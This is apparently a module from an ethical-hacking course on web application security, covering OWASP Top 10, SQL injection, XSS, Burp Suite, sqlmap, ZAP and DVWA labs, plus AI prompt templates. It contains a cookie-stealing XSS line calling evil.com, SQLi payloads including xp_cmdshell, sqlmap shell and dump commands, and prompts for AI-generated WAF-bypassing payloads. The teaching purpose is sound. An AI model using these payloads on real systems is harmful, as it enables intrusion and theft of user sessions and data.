# Module 04: Web Application Security

> **⏱️ Estimated Time:** 3-4 Weeks | **🎯 Level:** Intermediate | **📦 Kali Category:** Web Application Analysis

---

## 🧠 PART 1: THEORY

### 4.1 Why Web Application Security?

Over 75% of all cyber attacks target web applications. Every company has a website, web portal, or API — and they're all potential entry points.

```
┌──────────────────────────────────────────────┐
│              WEB APPLICATION                  │
│  ┌─────────┐  ┌──────────┐  ┌─────────────┐ │
│  │ CLIENT  │  │  SERVER  │  │  DATABASE   │ │
│  │Browser  │─▶│  Apache   │─▶│  MySQL      │ │
│  │XSS bugs │  │  Logic    │  │  SQL Inj.   │ │
│  │CSRF     │  │  flaws    │  │  NoSQL Inj. │ │
│  └─────────┘  └──────────┘  └─────────────┘ │
└──────────────────────────────────────────────┘
```

---

### 4.2 OWASP Top 10 (2021 Edition — Still Current for 2026)

The OWASP Top 10 is the **bible** of web application security. Master these.

| # | Vulnerability | One-Line Description | Real-World Example |
|---|--------------|---------------------|-------------------|
| **A01** | Broken Access Control | Users can access things they shouldn't | Change URL from `/user/123` to `/user/124` |
| **A02** | Cryptographic Failures | Sensitive data not properly encrypted | Passwords stored in plaintext, weak TLS |
| **A03** | Injection | Untrusted data sent to an interpreter | SQL Injection, Command Injection, LDAP Injection |
| **A04** | Insecure Design | Flaws in application logic/architecture | No rate limiting on login, missing 2FA |
| **A05** | Security Misconfiguration | Default settings, verbose errors | Default admin passwords, debug mode ON |
| **A06** | Vulnerable Components | Using outdated libraries | Old jQuery, vulnerable Log4j version |
| **A07** | Auth Failures | Weak authentication mechanisms | Predictable session tokens, no MFA |
| **A08** | Software & Data Integrity | Trusting unverified updates/data | Supply chain attacks, deserialization |
| **A09** | Logging & Monitoring | Not detecting or responding to breaches | No alerts on brute-force attempts |
| **A10** | SSRF | Server fetches attacker-controlled URLs | Access internal AWS metadata from web app |

---

### 4.3 HTTP Fundamentals for Hackers

#### Essential HTTP Methods

```
GET     /page.php?id=1          ← Request data (visible in URL)
POST    /login.php              ← Send data (in request body)
PUT     /api/user/1             ← Update/replace data
DELETE  /api/user/1             ← Delete data
OPTIONS /                       ← What methods are allowed?
HEAD    /                       ← Like GET but no body (stealthy)
```

#### HTTP Status Codes You MUST Know

```
2xx Success    200 OK, 201 Created, 204 No Content
3xx Redirect   301 Moved Permanently, 302 Found
4xx Client Err 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found
5xx Server Err 500 Internal Error, 502 Bad Gateway, 503 Unavailable
```

#### Key HTTP Headers for Security Testing

```http
# Response headers that reveal info
Server: Apache/2.4.7 (Ubuntu)          ← Leaks server version
X-Powered-By: PHP/5.5.9                ← Leaks tech stack
Set-Cookie: session=abc123; HttpOnly   ← Session handling

# Security headers to check for (missing = vulnerability)
Strict-Transport-Security: max-age=...  ← Force HTTPS
Content-Security-Policy: ...            ← Prevent XSS
X-Frame-Options: DENY                   ← Prevent clickjacking
X-Content-Type-Options: nosniff         ← Prevent MIME sniffing
```

---

### 4.4 Deep Dive: SQL Injection

SQL Injection is still one of the most critical vulnerabilities. Here's how it works:

```sql
-- NORMAL QUERY (what the developer wrote):
SELECT * FROM users WHERE username = '[INPUT]' AND password = '[INPUT]';

-- ATTACKER INPUT for username: admin' --
-- RESULTING QUERY:
SELECT * FROM users WHERE username = 'admin' --' AND password = 'anything';
--                                         ^^^^ Everything after -- is a COMMENT!
-- Result: Logged in as admin without needing password!

-- UNION-BASED SQLi: Steal data from other tables
' UNION SELECT 1, username, password FROM users --
```

#### SQL Injection Types

| Type | How It Works | Difficulty |
|------|-------------|------------|
| **In-Band (Classic)** | Results shown on the same page | ⭐ Easy |
| **Error-Based** | Extract data through error messages | ⭐⭐ Medium |
| **Blind Boolean** | Ask true/false questions, infer from behavior | ⭐⭐⭐ Hard |
| **Blind Time-Based** | Use delays to infer data | ⭐⭐⭐ Hard |
| **Out-of-Band** | Data sent via DNS/HTTP to attacker server | ⭐⭐⭐⭐ Hard |

---

### 4.5 XSS (Cross-Site Scripting)

```html
<!-- REFLECTED XSS: Injected in request, reflected in response -->
<!-- URL: http://target.com/search?q=<script>alert(1)</script> -->

<!-- STORED XSS: Injected into database, shown to all visitors -->
<!-- Comment field: --> <script>fetch('http://evil.com/?c='+document.cookie)</script>

<!-- DOM-BASED XSS: Vulnerability in client-side JavaScript -->
<script>
    // Vulnerable code
    document.write("<h1>" + location.hash.substring(1) + "</h1>");
    // URL: http://target.com/#<img src=x onerror=alert(1)>
</script>
```

---

## 🔨 PART 2: PRACTICE

### Lab 4.1: Burp Suite — Your Web Hacking Companion

```bash
# Start Burp Suite Community Edition (free, pre-installed on Kali)
burpsuite

# CONFIGURE YOUR BROWSER:
# 1. Set proxy to 127.0.0.1:8080
# 2. Install Burp's CA certificate for HTTPS interception
# 3. Browse to http://burpsuite → download CA cert
# 4. Import into browser's trusted certificates

# BURP WORKFLOW:
# 1. "Proxy" tab → "Intercept is on"
# 2. Browse target site → requests captured
# 3. Right-click → "Send to Repeater" (for manual testing)
# 4. Modify parameters, resend, observe responses
# 5. "Send to Intruder" (for automated fuzzing)
```

#### Burp Suite Key Features

| Feature | What It Does | When To Use |
|---------|-------------|-------------|
| **Proxy** | Intercepts browser traffic | ALWAYS — the core of Burp |
| **Repeater** | Modify & resend single requests | Manual parameter testing |
| **Intruder** | Automated parameter fuzzing | Brute-forcing, enumeration |
| **Decoder** | Encode/decode data | URL decode, Base64, hex |
| **Comparer** | Compare two responses | Finding subtle differences |
| **Sequencer** | Analyze token randomness | Testing session token strength |
| **Scanner** | Automated vulnerability scanning | Pro version only ($$$) |

### Lab 4.2: SQLMap — Automated SQL Injection

```bash
# Target: Metasploitable or DVWA (Damn Vulnerable Web App)

# Step 1: Capture a vulnerable request in Burp
# Look for GET/POST parameters like ?id=1 or form fields

# Step 2: Save request to file (right-click → "Save item")

# Step 3: Run SQLMap
sqlmap -r request.txt                          # From request file
sqlmap -u "http://target.com/page.php?id=1"   # From URL

# Step 4: Database enumeration
sqlmap -r request.txt --dbs                    # List databases
sqlmap -r request.txt -D dbname --tables       # List tables
sqlmap -r request.txt -D dbname -T users --columns  # List columns
sqlmap -r request.txt -D dbname -T users -C username,password --dump  # Dump data

# Step 5: Advanced (careful!)
sqlmap -r request.txt --os-shell              # Get OS shell (if possible)
sqlmap -r request.txt --sql-shell             # Interactive SQL shell
```

### Lab 4.3: OWASP ZAP — Free Alternative to Burp Pro

```bash
# Start OWASP ZAP (pre-installed on Kali)
zap

# Automated Scan:
# 1. Enter target URL in "Quick Start"
# 2. Click "Attack" → "Automated Scan"
# 3. Wait for spidering + active scanning
# 4. Review "Alerts" tab for findings

# Manual Testing:
# 1. Set browser proxy to localhost:8080
# 2. Browse target site
# 3. Right-click sites in ZAP → "Attack" → "Active Scan"

# ZAP vs Burp (Free Tier):
# ZAP:  Free active scanner, better automation
# Burp: Better manual testing interface, more extensions
# USE BOTH!
```

### Lab 4.4: Set Up DVWA (Practice Target)

```bash
# DVWA = Damn Vulnerable Web Application
# Best practice target for web hacking

# On Kali: Install and run DVWA
cd /var/www/html
sudo git clone https://github.com/digininja/DVWA.git
sudo chmod -R 777 DVWA
cd DVWA/config
sudo cp config.inc.php.dist config.inc.php
# Edit config.inc.php with database credentials
sudo service apache2 start
sudo service mysql start

# Access: http://localhost/DVWA
# Default credentials: admin / password
# Set difficulty to "Low" initially
```

### Lab 4.5: Complete Web App Attack Script

```python
#!/usr/bin/env python3
"""Web application vulnerability scanner (reconnaissance-focused)"""
import requests
import sys
from urllib.parse import urljoin, urlparse

def check_security_headers(url):
    """Check for missing security headers"""
    print("\n[*] Checking security headers...")
    try:
        r = requests.get(url, timeout=10, allow_redirects=True)
        headers = r.headers
        
        checks = {
            'Strict-Transport-Security': 'Missing HSTS - no HTTPS enforcement',
            'Content-Security-Policy': 'Missing CSP - XSS risk increased',
            'X-Frame-Options': 'Missing - vulnerable to clickjacking',
            'X-Content-Type-Options': 'Missing - MIME sniffing possible',
            'X-XSS-Protection': 'Missing - older XSS protection',
            'Referrer-Policy': 'Missing - referrer leakage possible',
        }
        
        for header, risk in checks.items():
            if header.lower() not in [h.lower() for h in headers.keys()]:
                print(f"  [!] {risk}")
            else:
                print(f"  [+] {header}: {headers[header]}")
                
        # Check for version disclosure
        if 'Server' in headers:
            print(f"  [!] Server header leaks: {headers['Server']}")
        if 'X-Powered-By' in headers:
            print(f"  [!] Powered-By header leaks: {headers['X-Powered-By']}")
            
    except Exception as e:
        print(f"  [-] Error: {e}")

def check_common_files(url):
    """Check for common sensitive files"""
    print("\n[*] Checking common sensitive files...")
    common = [
        'robots.txt', 'sitemap.xml', '.git/config', '.env',
        'backup/', 'admin/', 'phpinfo.php', 'wp-admin/',
        'console/', '.DS_Store', 'crossdomain.xml',
        'swagger.json', 'api-docs/', 'graphql',
    ]
    
    for path in common:
        test_url = urljoin(url, path)
        try:
            r = requests.get(test_url, timeout=5, allow_redirects=False)
            if r.status_code in [200, 301, 302, 403]:
                print(f"  [{'!}' if r.status_code==200 else '~'}] {test_url} → {r.status_code}")
        except:
            pass

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://localhost/DVWA"
    if not target.startswith('http'):
        target = 'http://' + target
    
    print(f"=== Web App Recon: {target} ===")
    check_security_headers(target)
    check_common_files(target)
    print("\n[*] Recon complete. Next: Intercept with Burp Suite!")
```

---

## 🤖 PART 3: AI TOOLS, PROMPTS & SHORTCUTS

### 4.1 AI Prompts for Web App Security

#### Prompt: Burp Suite Request Analyzer
```
I intercepted this HTTP request in Burp Suite. Analyze it for:
1. Any obvious injection points (parameters I should test)
2. Interesting headers that might reveal vulnerabilities
3. Session management weaknesses
4. What OWASP Top 10 categories might apply
5. Specific payloads I should try in each parameter

[PASTE BURP REQUEST]
```

#### Prompt: SQL Injection Coach
```
I'm testing a parameter for SQL injection. Here's the behavior:
- Normal input "1" → Returns user data
- Input "1'" → Returns database error: [PASTE ERROR]
- Input "1'--" → Returns user data (no error)

Given this behavior:
1. What type of SQL injection does this suggest?
2. Build a step-by-step exploitation path from here to extracting the users table
3. What sqlmap flags should I use for this scenario?
4. Show me the manual UNION injection query I should try next
```

#### Prompt: XSS Payload Generator
```
Generate 10 creative XSS payloads that:
1. Use different HTML tags (<img>, <svg>, <body>, <details>)
2. Bypass common WAF filters (event handler blacklists, angle bracket filters)
3. Use different JavaScript execution methods (onerror, onload, onfocus)
4. Include a payload that steals cookies and sends to a webhook
5. Include a payload that works in a <script> tag context
6. Include a payload that works in an HTML attribute context
7. Use DOM-based execution without <script>

Format each with the context it works in and expected result.
```

#### Prompt: OWASP Top 10 Study Guide
```
You're my web security tutor. For each of the OWASP Top 10 (A01-A10):
1. Give me a one-paragraph explanation with a real-world analogy
2. Show a simple vulnerable code example (PHP or Python/Flask)
3. Show the fixed version
4. Give me the exact curl/Burp test I can use to check for it
5. Name a famous breach that used this vulnerability

Make it interactive — quiz me after each one.
```

### 4.2 AI-Powered Web App Testing Workflow

```
1. Browse target app normally, capture traffic in Burp
   ↓
2. Export interesting requests → Paste into AI
   ↓ "Identify injection points and suggest test payloads"
3. Test AI-suggested payloads in Burp Repeater
   ↓
4. For SQLi: Feed error messages → AI refines attack
   ↓ "This error suggests X. Try Y next."
5. For complex vulns: Describe behavior → AI diagnoses
   ↓
6. AI generates proof-of-concept exploit script
   ↓
7. Test in sandbox, document finding
```

### 4.3 Web Security AI Tools

| Tool | Use Case | Budget |
|------|----------|--------|
| **ChatGPT/Claude** | Payload generation, vulnerability explanation | 🆓 Free |
| **Burp Suite Community** | Web proxy, repeater, decoder | 🆓 Free |
| **OWASP ZAP** | Automated web scanning, fuzzing | 🆓 Free |
| **Postman + AI prompts** | API testing with AI-generated test cases | 🆓 Free |
| **Arjun** (HTTP parameter discovery) | Find hidden parameters | 🆓 Free |
| **Burp Suite Pro** | Automated scanning, all features | 💰 $449/year |

### 4.4 AI-Generated Payload Libraries

```bash
# Ask AI to generate wordlists for fuzzing
# Prompt: "Generate 50 SQL injection test strings including:
# - Union-based, error-based, time-based, blind
# - MySQL, PostgreSQL, MSSQL, Oracle variants
# - WAF bypass techniques
# Format as one payload per line, comment after #"

# Example output you can save as sql_payloads.txt:
1' OR '1'='1
1' UNION SELECT 1,2,3-- -
1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -
1'; EXEC xp_cmdshell('whoami')-- -
```

---

## 📋 Module 04 Checklist

- [ ] Can set up and use Burp Suite (proxy, repeater, intruder)
- [ ] Understand all OWASP Top 10 at a practical level
- [ ] Can manually test for SQL injection
- [ ] Can run SQLMap effectively
- [ ] Can identify and test for XSS vulnerabilities
- [ ] Have set up and hacked DVWA on low/medium difficulty
- [ ] Can use OWASP ZAP for automated scanning
- [ ] Generated and tested AI-suggested payloads
- [ ] Written a web app security scanning script

---

## 📚 Module 04 Resources

| Resource | Link |
|----------|------|
| OWASP Top 10 | [owasp.org/Top10](https://owasp.org/www-project-top-ten/) |
| PortSwigger Web Security Academy (FREE!) | [portswigger.net/web-security](https://portswigger.net/web-security) |
| OWASP Testing Guide | [owasp.org/testing-guide](https://owasp.org/www-project-web-security-testing-guide/) |
| SQLMap Wiki | [github.com/sqlmapproject/sqlmap/wiki](https://github.com/sqlmapproject/sqlmap/wiki) |
| PayloadsAllTheThings | [github.com/swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) |
| SANS SEC542 Web App Pen Testing | [sans.org](https://www.sans.org/cyber-security-courses/web-app-penetration-testing-ethical-hacking/) |

**Next:** [Module 05: Exploitation & Post-Exploitation ➡️](./module-05-exploitation.md)
